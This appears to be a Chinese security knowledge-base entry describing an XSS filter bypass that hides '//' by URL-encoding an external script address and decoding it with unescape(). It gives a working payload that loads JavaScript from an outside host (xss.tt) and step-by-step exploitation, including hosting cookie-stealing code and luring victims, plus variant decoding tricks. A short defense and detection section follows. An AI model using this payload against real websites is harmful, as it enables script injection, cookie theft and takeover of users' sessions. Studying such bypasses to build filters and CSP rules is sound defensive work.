---
id: web-generic-xss-unescape-urlencoded-external-script-src-bypass
title: XSS 用 unescape() 解码 URL 编码的外链地址绕过 // 拦截：createElement('script').src=unescape('http%3A%2F%2F...')
type: scenario
domain: web
path: web/generic/xss
technique: unescape-urlencoded-script-src-double-slash-bypass
tags:
- web
- xss
- unescape
- url-encoding
- filter-bypass
- script-src
cve: []
severity: low
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T19:45:21+08:00'
  notes: 已对照原文全文核对：unescape() 对 URL 编码串解码、拦截 // 时先编码再解码、<svg/onload=appendChild(createElement('script')).src=unescape('http%3A%2F%2Fxss.tt%2F1te')> 载荷与原文一致。原文无本地图片。无 sources/source_url，domain 与 path 首段一致，未含赛事名；无版本声明。
url: /docs/web/generic/xss/web-generic-xss-unescape-urlencoded-external-script-src-bypass/
draft: false
kb_aliases:
- unescape 绕过 //
- URL 编码外链 script
- createElement script unescape src
- 双斜杠 过滤 bypass XSS
- '%3A%2F%2F 外链'
---

## 一句话结论

当过滤器拦截 `//`（外链协议字面量）时，可在 XSS payload 里写 `unescape('http%3A%2F%2F...')`：运行时解码还原成 `http://...`，不出现 `//` 字面量，再赋给动态创建的 script 的 `src` 加载外部 JS——`<svg/onload=appendChild(createElement('script')).src=unescape('http%3A%2F%2Fxss.tt%2F1te')>`。

## 原理

- **unescape() 解码**：`unescape()` 对 `escape()` 编码过的字符串（`%XX`/`%uXXXX`）做解码并返回原字符串。把外链 URL 的 `:`、`/` 编码后，源码里就没有 `//` 或 `http://` 连续字面量。
- **动态插入 script**：`createElement('script')` 建节点、`appendChild` 插入文档、设置 `.src` 为解码结果（`appendChild(...).src=...` 链式赋值），浏览器按脚本加载并执行外链 JS。
- **为什么可行**：这是“过滤器看字符串、浏览器看解码后结果”的经典差分——过滤规则只匹配 `//` 字面量时，编码变体在页面运行时才还原为真实 URL；`unescape` 是全局函数，在事件处理器上下文可直接调用（虽已废弃但浏览器仍保留）。
- **边界**：若站点有 CSP 限制 script-src 外域，或过滤 `unescape`/`createElement`/`src` 等关键字，需要换其他解码原语或加载方式。

## 触发条件

- 存在可执行内联 JS 的注入点（原文为 `<svg/onload=...>` 事件属性）。
- 黑名单只拦 `//`、`http://` 一类字面量，未拦 `unescape`、`createElement('script')`、`.src` 赋值。
- 目标页无严格 CSP 禁止外部脚本；攻击者自有可托管 JS 的外站。
- 浏览器支持 `unescape`（历史兼容保留）。

## 利用步骤

1. 找 HTML 事件型注入点（如 `<svg/onload=...>`），确认 `onload` 等可触发、过滤器拦截的是 `//`。
2. 把外链地址 URL 编码：`http://xss.tt/1te` → `http%3A%2F%2Fxss.tt%2F1te`（可用 `escape()` 或任意 URL 编码）。
3. 构造 payload 注入：`<svg/onload=appendChild(createElement('script')).src=unescape('http%3A%2F%2Fxss.tt%2F1te')>`。
4. 在攻击者站点托管 JS（如 `xss.tt/1te` 里写 `alert(1)` 或窃取 cookie 的代码）。
5. 诱导受害者访问，onload 触发后动态加载并执行外链 JS。

## PoC

```html
<svg/onload=appendChild(createElement('script')).src=unescape('http%3A%2F%2Fxss.tt%2F1te')>
```

外链 JS（放攻击者服务器 `/1te`）：

```javascript
alert(1)   // 或读取 document.cookie / 外带数据
```

等价展开（便于对照，实际按原文链式写法）：

```javascript
var s = document.createElement('script');
document.body.appendChild(s);
s.src = unescape('http%3A%2F%2Fxss.tt%2F1te');   // -> "http://xss.tt/1te"
```

## 变体与关联

- 关联：[[web-generic-xss-admin-review-img-attr-breakout-charcode]]（属性逃逸 + String.fromCharCode 编码内联脚本，同类“编码原语绕字面量过滤”）。
- 关联：[[web-generic-xss-location-hash-tail-eval-executor-payload]]（同文另一技巧：location.hash 尾部执行器载荷）。
- 变体（解码原语替换）：`decodeURIComponent`、`decodeURI`、`atob`（base64）、`String.fromCharCode(...)`、`\x2f\x2f` 十六进制转义、`\/\/` 反斜杠等，都可用于隐藏 `//`。
- 变体（加载方式）：`fetch`/XHR 取脚本再 `eval`；`import()`；`<iframe src=...>` 等。
- 变体（CSP 存在时）：改走同源跳转/JSONP/白名单域托管等（超出本文范围）。

## 检测与防御

- CSP：`script-src 'self'`（禁止外域与内联事件），开启 `script-src-attr 'none'`。
- 输入过滤：黑名单需同时拦 `unescape`、`decodeURI*`、`atob`、`fromCharCode`、`createElement`、`src` 组合等，并用白名单化的 HTML 净化/上下文编码替代黑名单。
- 输出编码：事件属性上下文不允许用户输入，HTML 属性值做转义。
- 检测：请求/页面中出现 `unescape(`、`%3A%2F%2F` 等编码 URL 特征；监控外链脚本加载到未知域。
